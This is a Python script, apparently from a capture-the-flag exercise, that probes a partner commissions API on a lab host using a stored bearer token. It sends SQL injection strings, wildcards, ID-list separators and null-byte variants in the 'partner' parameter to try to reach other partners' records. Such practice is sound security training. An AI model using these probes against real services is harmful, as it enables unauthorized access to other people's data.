import json, urllib.request, urllib.error, time, urllib.parse
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
ptok=open("/tmp/argus_ctf_ferrymoor/partner_token_fresh.txt").read().strip()
def req(path,token=ptok):
    h={"Accept":"application/json","User-Agent":"argus/1.0"}
    if token: h["Authorization"]="Bearer "+token
    r=urllib.request.Request(BASE+path,headers=h,method="GET")
    try:
        with urllib.request.urlopen(r,timeout=30) as resp: return resp.status,resp.read().decode(),dict(resp.headers)
    except urllib.error.HTTPError as e: return e.code,e.read().decode(),dict(e.headers)
    except Exception as e: return -1,str(e),{}
# rate limit headers
s,b,h=req("/api/partner/v1/commissions")
print("headers:",{k:v for k,v in h.items() if 'rate' in k.lower() or 'limit' in k.lower() or 'remain' in k.lower()})
vals=["PA-3RYPFXUC' OR '1'='1","PA-3RYPFXUC'--","*","%","PA-%","PA-3RY%","PA-3RYPFXUC,PA-COCHVMFM","PA-3RYPFXUC|PA-COCHVMFM","PA-3RYPFXUC.PA-COCHVMFM","ALL","all","PA-*","{PA-3RYPFXUC}","PA-3RYPFXUC%00","PA-3RYPFXUC "," pa-3rypfxuc"]
for v in vals:
    s,b,h=req("/api/partner/v1/commissions?partner="+urllib.parse.quote(v,safe=''))
    print(repr(v),"->",s,b[:110])
    time.sleep(0.5)
